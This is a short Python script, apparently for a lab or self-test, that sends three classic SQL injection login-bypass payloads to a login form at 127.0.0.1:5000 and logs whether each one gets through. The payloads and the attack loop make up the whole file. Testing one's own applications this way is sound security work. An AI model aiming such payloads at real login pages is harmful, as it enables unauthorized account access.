import requests
from datetime import datetime

TARGET_URL = "http://127.0.0.1:5000/login"

# Payload SQL Injection untuk bypass login
PAYLOADS = [
    {"username": "admin", "password": "' OR '1'='1"},
    {"username": "' OR '1'='1", "password": "anything"},
    {"username": "admin' --", "password": "x"}
]

LOG_FILE = "sqli_logs.txt"

def log_result(payload, status):
    with open(LOG_FILE, "a") as f:
        f.write(f"[{datetime.now()}] {payload} => {status}\n")

def run_sqli_attack():
    print("Starting SQL Injection attack simulation...\n")

    for payload in PAYLOADS:
        response = requests.post(TARGET_URL, data=payload)

        if "Login Success" in response.text:
            status = "VULNERABLE (Login Bypassed)"
            print(f"[!] {status} using payload: {payload}")
        else:
            status = "SAFE"
            print(f"[+] {status} for payload: {payload}")

        log_result(payload, status)

if __name__ == "__main__":
    run_sqli_attack()